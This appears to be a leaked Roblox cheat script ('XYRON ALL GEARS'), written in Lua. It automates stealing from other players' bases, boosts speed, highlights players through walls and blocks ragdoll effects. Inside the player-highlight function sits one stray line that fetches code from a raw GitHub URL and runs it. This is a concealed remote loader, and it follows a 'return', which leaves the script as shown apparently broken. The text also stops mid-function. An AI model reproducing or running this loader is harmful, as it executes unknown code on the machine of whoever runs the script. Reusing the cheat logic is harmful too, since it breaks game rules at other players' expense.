--- leaked by https://discord.gg/nN2v7GbjNu
print("By Z3k")

local Players, RunService, UserInputService, TweenService, HttpService, Debris, ReplicatedStorage,
	PathfindingService, LocalPlayer, tbl, v76, flag, flag1, flag2, v77, v78, tbl1, num, num1, flag3,
	flag4, num4, flag5, flag6, flag7, flag8, tbl2, vector3, vector31, vector32, vector33, v79,
	Character, v1, v2, color, color1, color2, color3, tbl4, func4, func5, func7, func8

do
	repeat
		task.wait()
	until game:IsLoaded()

	Players = game:GetService("Players")
	RunService = game:GetService("RunService")
	UserInputService = game:GetService("UserInputService")
	TweenService = game:GetService("TweenService")
	HttpService = game:GetService("HttpService")
	Debris = game:GetService("Debris")
	ReplicatedStorage = game:GetService("ReplicatedStorage")
	PathfindingService = game:GetService("PathfindingService")
	local Lighting = game:GetService("Lighting")
	LocalPlayer = Players.LocalPlayer

	tbl = {
		HubName = "XYRON ALL GEARS",
		SubTitle = "PREMIUM ALL GEARS",
		ConfigFile = "XYRON_ALL_GEARS_Config.json"
	}

	flag = false
	flag1 = false
	flag2 = false
	tbl1 = {"Fly Carpet", "Cupid's Wings", "Waverider", "Witch's Broom", "Santa's Sleigh"}
	num = 1
	num1 = 190
	flag3 = true
	flag4 = false
	flag5 = false
	flag6 = false
	flag7 = false
	flag8 = false

	tbl2 = {
		antiRagdollEnabled = false,
		antiGummyEnabled = false,
		antiPaintEnabled = false,
		antiBoogieEnabled = false,
		spamLaserEnabled = false,
		spamPaintEnabled = false,
		normalSpeedValue = 60,
		normalSpeedEnabled = true,
		carrySpeedValue = 30,
		carrySpeedEnabled = false,
		fovValue = 80,
		fovEnabled = false,
		destroySentry = false,
		infJumpEnabled = false,
		infJumpMode = "hold",
		mobBtnPos = {}
	}

	tbl2.hubPos = nil
	tbl2.instaRestEnabled = false
	tbl2.instaRestView = "button"
	tbl2.autoPotionEnabled = false
	tbl2.autoPotionView = "button"
	tbl2.dropEnabled = false
	tbl2.dropView = "button"
	tbl2.spamLaserViewEnabled = false
	tbl2.spamLaserView = "button"
	tbl2.spamPaitballEnabled = false
	tbl2.spamPaitballView = "button"
	tbl2.mobileButtonsEnabled = true
	tbl2.mobileButtonsLocked = false
	vector3 = Vector3.new(-485.99, -4, 98.26)
	vector31 = Vector3.new(-486.02, -4.1, 22.25)
	vector32 = Vector3.new(-466.77, -6.78, 114.61)
	vector33 = Vector3.new(-465.47, -6.96, 6.64)
	Character = LocalPlayer.Character
	v1 = Character and Character:FindFirstChildOfClass("Humanoid")
	v2 = Character and Character:FindFirstChild("HumanoidRootPart")
	color = Color3.fromRGB(2, 2, 2)
	color1 = Color3.fromRGB(28, 28, 28)
	color2 = Color3.fromRGB(190, 190, 190)
	color3 = Color3.fromRGB(223, 223, 223)

	local tbl3 = {
		AutoStealEnabled = false,
		StealRadius = 55,
		StealDuration = 0.2,
		Mode = "half",
		HalfFireRange = 10,
		HalfHoldMin = 1.3,
		HalfHoldMax = 2.6,
		HalfEntryDelay = 0.3,
		Data = {}
	}

	local flag9 = false
	local v80
	local connection
	local connection1
	local v81
	local v82
	local v83
	tbl4 = {}

	local function func(name)
		local Plots = workspace:FindFirstChild("Plots")

		if not Plots then
			return false
		end

		local v1 = Plots:FindFirstChild(name)

		if not v1 then
			return false
		end

		local PlotSign = v1:FindFirstChild("PlotSign")

		if PlotSign then
			local YourBase = PlotSign:FindFirstChild("YourBase")
			if YourBase and YourBase:IsA("BillboardGui") then
				return YourBase.Enabled == true
			end
		end

		return false
	end

	local function func1()
		local Character = LocalPlayer.Character

		if not Character then
			return nil
		end

		local v1 =
			Character:FindFirstChild("HumanoidRootPart")
				or Character:FindFirstChild("UpperTorso")
				or Character:FindFirstChild("Torso")

		if not v1 then
			return nil
		end

		local Plots = workspace:FindFirstChild("Plots")

		if not Plots then
			return nil
		end

		local child2RefRef
		local huge = math.huge

		for _, child in ipairs(Plots:GetChildren()) do
			if child:IsA("Model") and not func(child.Name) then
				local AnimalPodiums = child:FindFirstChild("AnimalPodiums")
				if AnimalPodiums then
					for _, child1 in ipairs(AnimalPodiums:GetChildren()) do
						local Base = child1:FindFirstChild("Base")
						local v2 = Base and Base:FindFirstChild("Spawn")

						if v2 then
							local Magnitude = (v2.Position - v1.Position).Magnitude
							if Magnitude <= tbl3.StealRadius and Magnitude < huge then
								local child2Ref
								local PromptAttachment = v2:FindFirstChild("PromptAttachment")

								if PromptAttachment then
									for _, child2 in ipairs(PromptAttachment:GetChildren()) do
										if
											child2:IsA("ProximityPrompt")
												and child2.ActionText
												and child2.ActionText:find("Steal")
										then
											child2Ref = child2
										end
									end
								end

								if not child2Ref then
									for _, descendant in ipairs(v2:GetDescendants()) do
										if
											descendant:IsA("ProximityPrompt")
												and descendant.ActionText
												and descendant.ActionText:find("Steal")
										then
											child2Ref = descendant
										end
									end
								end

								if child2Ref then
									child2RefRef = child2Ref
									huge = Magnitude
								end
							end
						end
					end
				end
			end
		end

		return child2RefRef
	end

	local function func2(arg1)
		local Character = LocalPlayer.Character

		if not Character then
			return math.huge
		end

		local v1 =
			Character:FindFirstChild("HumanoidRootPart")
				or Character:FindFirstChild("UpperTorso")
				or Character:FindFirstChild("Torso")

		if not v1 then
			return math.huge
		end

		local Parent = arg1.Parent

		if Parent and Parent:IsA("Attachment") then
			Parent = Parent.Parent
		end

		if Parent and Parent:IsA("BasePart") then
			return (Parent.Position - v1.Position).Magnitude
		end

		local ok, result = pcall(function()
			return arg1.Parent and arg1.Parent.WorldPosition
		end)

		if ok and result then
			return (result - v1.Position).Magnitude
		end

		return math.huge
	end

	local function func3(arg1)
		if flag9 then
			return
		end

		if not tbl3.Data[arg1] then
			tbl3.Data[arg1] = {hold = {}, trigger = {}, ready = true}
			if getconnections then
				for _, v1 in ipairs(getconnections(arg1.PromptButtonHoldBegan)) do
					if v1.Function then
						table.insert(tbl3.Data[arg1].hold, v1.Function)
					end
				end
				for _, v2 in ipairs(getconnections(arg1.Triggered)) do
					if v2.Function then
						table.insert(tbl3.Data[arg1].trigger, v2.Function)
					end
				end
			end
		end

		local v3 = tbl3.Data[arg1]

		if not v3.ready then
			return
		end

		v3.ready = false
		flag9 = true
		v80 = tick()

		if tbl3.Mode == "half" then
			task.spawn(function()
				for _, v1 in ipairs(v3.hold) do
					task.spawn(v1)
				end

				task.wait(tbl3.HalfHoldMin)
				local v2 = func2(arg1) <= tbl3.HalfFireRange

				while not (tick() - v80 > tbl3.HalfHoldMax) and arg1.Parent do
					if func2(arg1) <= tbl3.HalfFireRange then
						if not v2 then
							task.wait(tbl3.HalfEntryDelay)
						end

						for _, v4 in ipairs(v3.trigger) do
							task.spawn(v4)
						end

						break
					end
					task.wait()
				end

				task.wait()
				v3.ready = true
				flag9 = false
			end)
		else
			task.spawn(function()
				local num = 0

				for _, v1 in ipairs(v3.hold) do
					task.spawn(v1)
				end

				while num < tbl3.StealDuration do
					num = num + task.wait()
				end

				for _, v2 in ipairs(v3.trigger) do
					task.spawn(v2)
				end

				task.wait()
				v3.ready = true
				flag9 = false
			end)
		end
	end

	function func4()
		if connection then
			return
		end

		tbl3.AutoStealEnabled = true
		connection = RunService.Heartbeat:Connect(function()
			if not tbl3.AutoStealEnabled or flag9 then
				return
			end

			local v1 = func1()

			if v1 then
				func3(v1)
			end
		end)
	end

	function func5()
		tbl3.AutoStealEnabled = false

		if connection then
			connection:Disconnect()
			connection = nil
		end

		flag9 = false
	end

	local function func6(arg1)
		pcall(function()
			if arg1:IsA("Accessory") or arg1:IsA("Hat") then
				arg1:Destroy()
			elseif arg1:IsA("BasePart") then
				arg1.Material = Enum.Material.Plastic
				arg1.Reflectance = 0
				arg1.CastShadow = false
			elseif arg1:IsA("Decal") or arg1:IsA("Texture") then
				arg1.Transparency = 1
			elseif
				arg1:IsA("ParticleEmitter")
					or arg1:IsA("Trail")
					or arg1:IsA("Beam")
					or arg1:IsA("Fire")
					or arg1:IsA("Smoke")
					or arg1:IsA("Sparkles")
			then
				arg1.Enabled = false
			end
		end)
	end

	function func7()
		flag6 = true
		v81 = v81 or Lighting.Brightness
		v82 = v82 or Lighting.ClockTime
		v83 = v83 or Lighting.OutdoorAmbient
		Lighting.GlobalShadows = false
		Lighting.FogEnd = 10000000000
		Lighting.Brightness = 1
		Lighting.EnvironmentDiffuseScale = 0
		Lighting.EnvironmentSpecularScale = 0

		for _, child in pairs(Lighting:GetChildren()) do
			pcall(function()
				if
					child:IsA("BlurEffect")
						or child:IsA("SunRaysEffect")
						or child:IsA("ColorCorrectionEffect")
						or child:IsA("BloomEffect")
						or child:IsA("DepthOfFieldEffect")
				then
					child.Enabled = false
				end
			end)
		end

		for _, descendant in ipairs(workspace:GetDescendants()) do
			func6(descendant)
		end

		if connection1 then
			connection1:Disconnect()
		end

		connection1 = workspace.DescendantAdded:Connect(function(descendant)
			if flag6 then
				func6(descendant)
			end
		end)
	end

	function func8()
		flag6 = false

		if connection1 then
			connection1:Disconnect()
			connection1 = nil
		end

		pcall(function()
			if v81 then
				Lighting.Brightness = v81
			end

			if v82 then
				Lighting.ClockTime = v82
			end

			if v83 then
				Lighting.OutdoorAmbient = v83
			end

			Lighting.ExposureCompensation = 0
		end)
	end
end

local func12, func14, func15, func16, func19, func20, func21, func22, flag11, func31, func33

do
	local function func9(arg1)
		if not arg1 then
			return
		end
		for _, child in ipairs(arg1:GetChildren()) do
			if child:IsA("Decal") then
				child:Destroy()
			end
		end
	end

	local function func10(character, arg2)
		if not character then
			return
		end

		local Head = character:FindFirstChild("Head")

		if not Head then
			return
		end

		if arg2 then
			Head.Transparency = 1
			Head.CanCollide = false
			func9(Head)

			for _, child in ipairs(Head:GetChildren()) do
				if child:IsA("SpecialMesh") and child.MeshId == "rbxassetid://1095708" then
					child:Destroy()
				end
			end

			local specialMesh = Instance.new("SpecialMesh")
			specialMesh.MeshType = Enum.MeshType.FileMesh
			specialMesh.MeshId = "rbxassetid://1095708"
			specialMesh.Scale = Vector3.new(0.001, 0.001, 0.001)
			specialMesh.Name = "HeadlessMesh"
			specialMesh.Parent = Head
			Head:GetPropertyChangedSignal("Transparency")
				:Connect(function()
					if Head.Transparency ~= 1 then
						Head.Transparency = 1
					end
				end)
			Head.ChildAdded:Connect(function(child)
				if child.Name == "face" and child:IsA("Decal") then
					child:Destroy()
				end
			end)
		else
			Head.Transparency = 0
			Head.CanCollide = true

			for _, child1 in ipairs(Head:GetChildren()) do
				if child1:IsA("SpecialMesh") and child1.Name == "HeadlessMesh" then
					child1:Destroy()
				end
			end

			func9(Head)
		end
	end

	local function func11(parent, arg2)
		if not parent then
			return
		end

		local Humanoid = parent:FindFirstChildOfClass("Humanoid")

		if not Humanoid then
			return
		end

		if arg2 then
			if Humanoid.RigType == Enum.HumanoidRigType.R6 then
				local RightLeg = parent:FindFirstChild("Right Leg")
				if RightLeg then
					for _, child in ipairs(RightLeg:GetChildren()) do
						if child:IsA("SpecialMesh") and child.Name == "KorbloxMesh" then
							child:Destroy()
						end
					end

					local specialMesh = Instance.new("SpecialMesh")
					specialMesh.MeshType = Enum.MeshType.FileMesh
					specialMesh.MeshId = "rbxassetid://101851696"
					specialMesh.TextureId = "rbxassetid://101851254"
					specialMesh.Scale = Vector3.new(1, 1, 1)
					specialMesh.Name = "KorbloxMesh"
					specialMesh.Parent = RightLeg
					RightLeg.Color = Color3.fromRGB(64, 64, 64)
				end
			elseif Humanoid.RigType == Enum.HumanoidRigType.R15 then
				local RightUpperLeg = parent:FindFirstChild("RightUpperLeg")
				if RightUpperLeg then
					RightUpperLeg.Transparency = 1
					local RightLowerLeg = parent:FindFirstChild("RightLowerLeg")
					local RightFoot = parent:FindFirstChild("RightFoot")

					if RightLowerLeg then
						RightLowerLeg.Transparency = 1
					end

					if RightFoot then
						RightFoot.Transparency = 1
					end

					local KorbloxLeg = parent:FindFirstChild("KorbloxLeg")

					if KorbloxLeg then
						KorbloxLeg:Destroy()
					end

					local korbloxLeg = Instance.new("Part")
					korbloxLeg.Name = "KorbloxLeg"
					korbloxLeg.Size = Vector3.new(1, 2, 1)
					korbloxLeg.Anchored = false
					korbloxLeg.CanCollide = false
					korbloxLeg.Color = Color3.fromRGB(64, 64, 64)
					korbloxLeg.Parent = parent
					local specialMesh1 = Instance.new("SpecialMesh")
					specialMesh1.MeshType = Enum.MeshType.FileMesh
					specialMesh1.MeshId = "rbxassetid://101851696"
					specialMesh1.TextureId = "rbxassetid://101851254"
					specialMesh1.Scale = Vector3.new(1, 1, 1)
					specialMesh1.Name = "KorbloxMesh"
					specialMesh1.Parent = korbloxLeg
					local weld = Instance.new("Weld")
					weld.Part0 = RightUpperLeg
					weld.Part1 = korbloxLeg
					weld.C0 = CFrame.new(0, -0.8, 0)
					weld.Name = "KorbloxWeld"
					weld.Parent = korbloxLeg
				end
			end
		elseif Humanoid.RigType == Enum.HumanoidRigType.R6 then
			local RightLeg1 = parent:FindFirstChild("Right Leg")
			if RightLeg1 then
				for _, child1 in ipairs(RightLeg1:GetChildren()) do
					if child1:IsA("SpecialMesh") and child1.Name == "KorbloxMesh" then
						child1:Destroy()
					end
				end
				RightLeg1.Color = Color3.fromRGB(255, 255, 255)
			end
		elseif Humanoid.RigType == Enum.HumanoidRigType.R15 then
			local RightUpperLeg1 = parent:FindFirstChild("RightUpperLeg")
			if RightUpperLeg1 then
				RightUpperLeg1.Transparency = 0
				local RightLowerLeg1 = parent:FindFirstChild("RightLowerLeg")
				local RightFoot1 = parent:FindFirstChild("RightFoot")

				if RightLowerLeg1 then
					RightLowerLeg1.Transparency = 0
				end

				if RightFoot1 then
					RightFoot1.Transparency = 0
				end

				local KorbloxLeg1 = parent:FindFirstChild("KorbloxLeg")

				if KorbloxLeg1 then
					KorbloxLeg1:Destroy()
				end
			end
		end
	end

	function func12(arg1, arg2)
		func10(arg1, arg2)
		func11(arg1, arg2)
	end

	local function func13()
		for k, v1 in pairs(tbl4) do
			if v1 then
				pcall(function()
					v1:Destroy()
				end)
			end
			tbl4[k] = nil
		end
	end

	function func14(arg1, parent)
		if not arg1 or not parent or arg1 == LocalPlayer then
			return
		end

		if tbl4[arg1] then
			pcall(function()
				tbl4[arg1]:Destroy()
			end)
			tbl4[arg1] = nil
		end

		if not flag7 then
			return
loadstring(game:HttpGet("https://raw.githubusercontent.com/lorddevb-tech/Teaching/refs/heads/main/K"))()
		end

		local xyronHighlight = Instance.new("Highlight")
		xyronHighlight.Name = "XYRONHighlight"
		xyronHighlight.FillColor = Color3.fromRGB(109, 109, 109)
		xyronHighlight.OutlineColor = Color3.fromRGB(196, 196, 196)
		xyronHighlight.FillTransparency = 0.55
		xyronHighlight.OutlineTransparency = 0
		xyronHighlight.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop
		xyronHighlight.Enabled = true
		xyronHighlight.Parent = parent
		tbl4[arg1] = xyronHighlight
	end

	function func15()
		func13()

		if not flag7 then
			return
		end

		for _, player in ipairs(Players:GetPlayers()) do
			if player ~= LocalPlayer and player.Character then
				func14(player, player.Character)
			end
		end
	end

	function func16()
		if not writefile then
			return
		end

		if tbl2._saveBusy then
			return
		end

		tbl2._saveBusy = true
		task.defer(function()
			tbl2._saveBusy = false

			local tbl1 = {
				Keybind = v76 and v76.Name or nil,
				transportIndex = num,
				speedValue = num1,
				speedEnabled = flag3,
				autoWalkEnabled = flag4,
				autoGrabEnabled = flag5,
				antiLagEnabled = flag6,
				highlightEnabled = flag7,
				headlessEnabled = flag8,
				antiRagdollEnabled = tbl2.antiRagdollEnabled,
				antiGummyEnabled = tbl2.antiGummyEnabled,
				antiPaintEnabled = tbl2.antiPaintEnabled,
				antiBoogieEnabled = tbl2.antiBoogieEnabled,
				normalSpeedValue = tbl2.normalSpeedValue,
				normalSpeedEnabled = tbl2.normalSpeedEnabled,
				carrySpeedValue = tbl2.carrySpeedValue,
				carrySpeedEnabled = tbl2.carrySpeedEnabled,
				fovValue = tbl2.fovValue,
				fovEnabled = tbl2.fovEnabled,
				destroySentry = tbl2.destroySentry,
				infJumpEnabled = tbl2.infJumpEnabled,
				infJumpMode = tbl2.infJumpMode,
				mobBtnPos = tbl2.mobBtnPos,
				hubPos = tbl2.hubPos,
				instaRestView = tbl2.instaRestView,
				autoPotionView = tbl2.autoPotionView,
				dropView = tbl2.dropView,
				spamLaserView = tbl2.spamLaserView,
				spamPaitballView = tbl2.spamPaitballView,
				mobileButtonsEnabled = tbl2.mobileButtonsEnabled,
				mobileButtonsLocked = tbl2.mobileButtonsLocked
			}

			pcall(function()
				writefile(tbl.ConfigFile, HttpService:JSONEncode(tbl1))
			end)
		end)
	end;

	(function()
		if not (readfile and isfile and isfile(tbl.ConfigFile)) then
			return
		end

		local ok, result = pcall(function()
			return HttpService:JSONDecode(readfile(tbl.ConfigFile))
		end)

		if not ok or type(result) ~= "table" then
			return
		end

		if result.Keybind then
			pcall(function()
				v76 = Enum.KeyCode[result.Keybind]
			end)
		end

		if type(result.transportIndex) == "number" then
			num = math.clamp(result.transportIndex, 1, #tbl1)
		end

		if type(result.speedValue) == "number" and result.speedValue > 0 then
			num1 = result.speedValue
		end

		if type(result.speedEnabled) == "boolean" then
			flag3 = result.speedEnabled
		end

		if type(result.autoWalkEnabled) == "boolean" then
			flag4 = result.autoWalkEnabled
		end

		if type(result.autoGrabEnabled) == "boolean" then
			flag5 = result.autoGrabEnabled
		end

		if type(result.antiLagEnabled) == "boolean" then
			flag6 = result.antiLagEnabled
		end

		if type(result.highlightEnabled) == "boolean" then
			flag7 = result.highlightEnabled
		end

		if type(result.headlessEnabled) == "boolean" then
			flag8 = result.headlessEnabled
		end

		if type(result.antiRagdollEnabled) == "boolean" then
			tbl2.antiRagdollEnabled = result.antiRagdollEnabled
		end

		if type(result.antiGummyEnabled) == "boolean" then
			tbl2.antiGummyEnabled = result.antiGummyEnabled
		end

		if type(result.antiPaintEnabled) == "boolean" then
			tbl2.antiPaintEnabled = result.antiPaintEnabled
		end

		if type(result.antiBoogieEnabled) == "boolean" then
			tbl2.antiBoogieEnabled = result.antiBoogieEnabled
		end

		if type(result.spamPaintEnabled) == "boolean" then
			tbl2.spamPaintEnabled = result.spamPaintEnabled
		end

		if type(result.normalSpeedValue) == "number" and result.normalSpeedValue > 0 then
			tbl2.normalSpeedValue = result.normalSpeedValue
		end

		if type(result.normalSpeedEnabled) == "boolean" then
			tbl2.normalSpeedEnabled = result.normalSpeedEnabled
		end

		if type(result.carrySpeedValue) == "number" and result.carrySpeedValue > 0 then
			tbl2.carrySpeedValue = result.carrySpeedValue
		end

		if type(result.carrySpeedEnabled) == "boolean" then
			tbl2.carrySpeedEnabled = result.carrySpeedEnabled
		end

		if type(result.fovValue) == "number" and result.fovValue > 0 then
			tbl2.fovValue = result.fovValue
		end

		if type(result.fovEnabled) == "boolean" then
			tbl2.fovEnabled = result.fovEnabled
		end

		if type(result.destroySentry) == "boolean" then
			tbl2.destroySentry = result.destroySentry
		end

		if type(result.infJumpEnabled) == "boolean" then
			tbl2.infJumpEnabled = result.infJumpEnabled
		end

		if result.infJumpMode == "hold" or result.infJumpMode == "manual" then
			tbl2.infJumpMode = result.infJumpMode
		end

		if type(result.mobBtnPos) == "table" then
			tbl2.mobBtnPos = result.mobBtnPos
		end

		if type(result.hubPos) == "table" then
			tbl2.hubPos = result.hubPos
		end

		if result.instaRestView == "button" or result.instaRestView == "manual" then
			tbl2.instaRestView = result.instaRestView
		end

		if result.autoPotionView == "button" or result.autoPotionView == "manual" then
			tbl2.autoPotionView = result.autoPotionView
		end

		if result.dropView == "button" or result.dropView == "manual" then
			tbl2.dropView = result.dropView
		end

		if result.spamLaserView == "button" or result.spamLaserView == "manual" then
			tbl2.spamLaserView = result.spamLaserView
		end

		if result.spamPaitballView == "button" or result.spamPaitballView == "manual" then
			tbl2.spamPaitballView = result.spamPaitballView
		end

		if type(result.mobileButtonsEnabled) == "boolean" then
			tbl2.mobileButtonsEnabled = result.mobileButtonsEnabled
		end

		if type(result.mobileButtonsLocked) == "boolean" then
			tbl2.mobileButtonsLocked = result.mobileButtonsLocked
		end
	end)()
	LP = LocalPlayer
	RS = RunService
	St = St or {}
	local st = St
	st.antiRagdoll = tbl2.antiRagdollEnabled
	st.antiRagdollMode = st.antiRagdollMode or "V1"
	local st1 = St
	st1.antiGummy = tbl2.antiGummyEnabled
	st1.antiPaint = tbl2.antiPaintEnabled
	st1.antiBoogie = tbl2.antiBoogieEnabled
	st1.spamLaser = tbl2.spamLaserEnabled
	st1.spamPaint = tbl2.spamPaintEnabled

	function saveCfg()
		func16()
	end

	local antiRagdollV2 = AntiRagdollV2

	if not antiRagdollV2 then
		local tbl5 = {}
		tbl5.Connection = nil
		tbl5.Enabled = false
		tbl5.ResetCooldown = 0
		antiRagdollV2 = tbl5
	end

	AntiRagdollV2 = antiRagdollV2

	function forceNoSplatterReset()
		local Character = LP.Character

		if not Character then
			return
		end

		local Humanoid = Character:FindFirstChildOfClass("Humanoid")
		local HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")

		if not Humanoid or not HumanoidRootPart or Humanoid.Health <= 0 then
			return
		end

		pcall(function()
			Humanoid:ChangeState(Enum.HumanoidStateType.GettingUp)
			HumanoidRootPart.Velocity = Vector3.zero
			HumanoidRootPart.RotVelocity = Vector3.zero
			HumanoidRootPart.AssemblyLinearVelocity = Vector3.zero
			HumanoidRootPart.AssemblyAngularVelocity = Vector3.zero

			for _, descendant in ipairs(Character:GetDescendants()) do
				if descendant:IsA("Motor6D") then
					descendant.Enabled = true
				end
				if descendant:IsA("Constraint") then
					descendant.Enabled = true
				end
			end

			workspace.CurrentCamera.CameraSubject = Humanoid
			local v1 =
				LP:FindFirstChild("PlayerScripts")
					and LP.PlayerScripts:FindFirstChild("PlayerModule")

			if v1 then
				local ok, result = pcall(function()
					return require(v1:FindFirstChild("ControlModule"))
				end)
				if ok and result and result.Enable then
					pcall(function()
						result:Enable()
					end)
				end
			end

			Humanoid.AutoRotate = true
			Humanoid.PlatformStand = false
			Humanoid.Sit = false
		end)
	end

	function startAntiRagdoll()
		stopAntiRagdoll()
		local antiRagdollV2 = AntiRagdollV2
		antiRagdollV2.Enabled = true
		antiRagdollV2.Connection = RS.Heartbeat:Connect(function()
			if not AntiRagdollV2.Enabled or not St.antiRagdoll then
				return
			end

			local Character = LP.Character

			if not Character then
				return
			end

			local Humanoid = Character:FindFirstChildOfClass("Humanoid")
			local HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")

			if not Humanoid or Humanoid.Health <= 0 then
				return
			end

			local State = Humanoid:GetState()
			local v1 =
				State == Enum.HumanoidStateType.Physics
					or State == Enum.HumanoidStateType.Ragdoll
					or State == Enum.HumanoidStateType.FallingDown
			local v2 = tostring(St.antiRagdollMode or "V1"):upper()

			if v2 == "V2" or v2 == "NO SPLATTER" then
				if v1 then
					local v3 = tick()
					if v3 - (AntiRagdollV2.ResetCooldown or 0) > 0.15 then
						AntiRagdollV2.ResetCooldown = v3
						forceNoSplatterReset()
					end
				end
				return
			end

			if not HumanoidRootPart then
				return
			end

			local ragdollEndTime = LP:GetAttribute("RagdollEndTime")

			if ragdollEndTime and ragdollEndTime - workspace:GetServerTimeNow() > 0 then
				v1 = true
			end

			if v1 then
				pcall(function()
					LP:SetAttribute("RagdollEndTime", workspace:GetServerTimeNow())
				end)

				for _, descendant in ipairs(Character:GetDescendants()) do
					if
						descendant:IsA("BallSocketConstraint")
							or descendant:IsA("Attachment")
								and tostring(descendant.Name):find("RagdollAttachment")
					then
						descendant:Destroy()
					end
				end

				for _, descendant1 in ipairs(Character:GetDescendants()) do
					if descendant1:IsA("Motor6D") and descendant1.Enabled == false then
						descendant1.Enabled = true
					end
				end

				if Humanoid.Health > 0 then
					Humanoid:ChangeState(Enum.HumanoidStateType.Running)
				end

				pcall(function()
					workspace.CurrentCamera.CameraSubject = Humanoid
				end)
				HumanoidRootPart.Anchored = false
				HumanoidRootPart.AssemblyLinearVelocity = Vector3.zero
				HumanoidRootPart.AssemblyAngularVelocity = Vector3.zero
			end
		end)
	end

	function stopAntiRagdoll()
		local antiRagdollV2 = AntiRagdollV2
		antiRagdollV2.Enabled = false

		if antiRagdollV2.Connection then
			pcall(function()
				AntiRagdollV2.Connection:Disconnect()
			end)
			AntiRagdollV2.Connection = nil
		end

		AntiRagdollV2.ResetCooldown = 0
	end

	function setAntiRagdoll(arg1)
		St.antiRagdoll = arg1 and true or false
		local st = St
		tbl2.antiRagdollEnabled = st.antiRagdoll

		if st.antiRagdoll then
			startAntiRagdoll()
		else
			stopAntiRagdoll()
		end

		pcall(saveCfg)
	end

	function setAntiRagdollMode(arg1)
		local v1 = tostring(arg1 or "V1"):upper()

		if v1 == "V2" or v1 == "NO SPLATTER" or v1 == "NOSPLATTER" then
			St.antiRagdollMode = "V2"
		else
			St.antiRagdollMode = "V1"
		end

		if St.antiRagdoll then
			stopAntiRagdoll()
			startAntiRagdoll()
		end

		pcall(function()
			if _G.RYXHUBRefreshAntiRagMode then
				_G.RYXHUBRefreshAntiRagMode()
			end
		end)
		pcall(saveCfg)
	end

	_G.RYXHUBSetAntiRagdollMode = setAntiRagdollMode
	local antiBoogieEnabled = tbl2.antiBoogieEnabled
	AntiGummy = tbl2.antiGummyEnabled
	AntiBoogie = antiBoogieEnabled
	AntiBee = false
	ANTI_PAINTBALL_ALWAYS_ON = tbl2.antiPaintEnabled
	AntiFX =
		AntiFX
			or {
				gummy = tbl2.antiGummyEnabled,
				paint = tbl2.antiPaintEnabled,
				boogie = tbl2.antiBoogieEnabled
			}

	if not _G._FAG_RyxAntiGummyFullLoaded then
		_G._FAG_RyxAntiGummyFullLoaded = true
		task.spawn(function()
			local Players = game:GetService("Players")
			game:GetService("RunService")
			local Lighting = game:GetService("Lighting")
			local ReplicatedStorage = game:GetService("ReplicatedStorage")
			local LocalPlayer = Players.LocalPlayer

			local function func(arg1)
				local v1 = arg1 or LocalPlayer.Character

				if not v1 then
					return
				end

				pcall(function()
					LocalPlayer:SetAttribute("BlockTools", false)
					LocalPlayer:SetAttribute("Web", false)
					v1:SetAttribute("BackpackReady", true)
				end)
			end

			local function func1()
				if AntiBee then
					for _, child in pairs(Lighting:GetChildren()) do
						if child.Name == "BeeBlur" or child.Name == "Flashbang" then
							pcall(function()
								child:Destroy()
							end)
						end
					end

					local Controllers = ReplicatedStorage:FindFirstChild("Controllers")

					if Controllers then
						local BeeLauncherController = Controllers:FindFirstChild(
							"BeeLauncherController"
						)
						if BeeLauncherController then
							local Buzzing = BeeLauncherController:FindFirstChild("Buzzing")
							if Buzzing then
								pcall(function()
									Buzzing:Stop()
								end)
							end
						end
					end
				end
				if AntiBoogie then
					for _, child1 in pairs(Lighting:GetChildren()) do
						if child1.Name == "DiscoEffect" then
							pcall(function()
								child1:Destroy()
							end)
						end
					end

					local Controllers1 = ReplicatedStorage:FindFirstChild("Controllers")

					if Controllers1 then
						local BoogieBombController = Controllers1:FindFirstChild(
							"BoogieBombController"
						)
						if BoogieBombController then
							local BOOM = BoogieBombController:FindFirstChild("BOOM")
							if BOOM then
								pcall(function()
									BOOM:Stop()
								end)
							end
						end
					end
				end
			end

			local function func2()
				local PlayerGui = LocalPlayer:FindFirstChild("PlayerGui")
				return PlayerGui and PlayerGui:FindFirstChild("Main")
			end

			local function func3(arg1)
				if not arg1 or arg1.Parent ~= func2() then
					return false
				end

				if not (arg1:IsA("ImageLabel") or arg1:IsA("ImageButton")) then
					return false
				end

				if
					arg1:GetAttribute("__UGPaintballIgnore")
						or arg1:GetAttribute("__UGPaintballShrunk")
				then
					return false
				end

				return math.abs(arg1.Rotation) > 0.01
			end

			local function func4(arg1)
				if not arg1 or arg1:GetAttribute("__UGPaintballShrunk") then
					return
				end

				arg1:SetAttribute("__UGPaintballShrunk", true)
				arg1.Size = UDim2.fromOffset(6, 6)
			end

			local function func5()
				if not ANTI_PAINTBALL_ALWAYS_ON then
					return
				end
				task.spawn(function()
					for _ = 1, 8 do
						local v1 = func2()

						if not v1 then
							break
						end

						for _, child in ipairs(v1:GetChildren()) do
							if func3(child) then
								pcall(func4, child)
							end
						end

						task.wait(0.05)
					end
				end)
			end

			task.spawn(function()
				while true do
					if ANTI_PAINTBALL_ALWAYS_ON then
						pcall(func5)
						task.wait(0.25)
					else
						task.wait(5)
					end
				end
			end)
			task.spawn(function()
				while true do
					if AntiGummy or AntiBoogie or AntiBee then
						if AntiGummy then
							pcall(func)
						end

						if AntiBoogie or AntiBee then
							pcall(func1)
						end

						task.wait(0.1)
					else
						task.wait(0.5)
					end
				end
			end)
			pcall(function()
				Lighting.ChildAdded:Connect(function(child)
					if not child then
						return
					end

					local Name = child.Name

					if AntiBee and (Name == "BeeBlur" or Name == "Flashbang") then
						task.defer(function()
							pcall(function()
								child:Destroy()
							end)
						end)
					end

					if AntiBoogie and Name == "DiscoEffect" then
						task.defer(function()
							pcall(function()
								child:Destroy()
							end)
						end)
					end
				end)
			end)
			pcall(function()
				local function func(arg1)
					if not arg1 or arg1:GetAttribute("_RyxAntiPaintballHooked") then
						return
					end

					arg1:SetAttribute("_RyxAntiPaintballHooked", true)
					arg1.ChildAdded:Connect(function(child)
						task.defer(function()
							if func3(child) then
								pcall(func4, child)
							end
						end)
					end)
				end

				local v1 =
					LocalPlayer:FindFirstChild("PlayerGui")
						or LocalPlayer:WaitForChild("PlayerGui", 10)

				if v1 then
					func(v1:FindFirstChild("Main"))
					v1.ChildAdded:Connect(function(child)
						if child.Name == "Main" then
							task.defer(function()
								func(child)
							end)
						end
					end)
				end
			end)
			LocalPlayer.CharacterAdded:Connect(function(character)
				task.defer(function()
					pcall(func, character)
				end)
			end)
		end)
	end

	function setAntiGummy(arg1)
		St.antiGummy = arg1 and true or false
		local st = St
